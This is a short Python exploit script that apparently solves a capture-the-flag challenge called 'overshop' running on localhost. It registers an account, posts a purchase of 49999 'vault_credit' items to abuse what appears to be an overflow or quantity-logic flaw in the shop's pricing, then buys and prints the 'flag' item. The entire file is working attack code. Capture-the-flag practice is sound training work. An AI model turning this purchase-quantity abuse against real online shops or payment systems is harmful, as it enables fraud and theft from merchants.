#!/usr/bin/env python3
import argparse
import secrets

import requests


def post(session: requests.Session, base: str, path: str, payload: dict) -> dict:
    resp = session.post(base + path, json=payload, timeout=5)
    resp.raise_for_status()
    return resp.json()


def main() -> None:
    parser = argparse.ArgumentParser(description="Exploit overshop challenge")
    parser.add_argument(
        "--url", default="http://127.0.0.1:8080", help="Base URL of overshop"
    )
    args = parser.parse_args()

    base = args.url.rstrip("/")

    session = requests.Session()

    creds = {"username": "catlover1984", "password": "catlover1984"}
    post(session, base, "/register", creds)

    post(session, base, "/buy", {"item_id": "vault_credit", "qty": 49999})
    bought = post(session, base, "/buy", {"item_id": "flag", "qty": 1})
    print(bought.get("flag", bought))


if __name__ == "__main__":
    main()
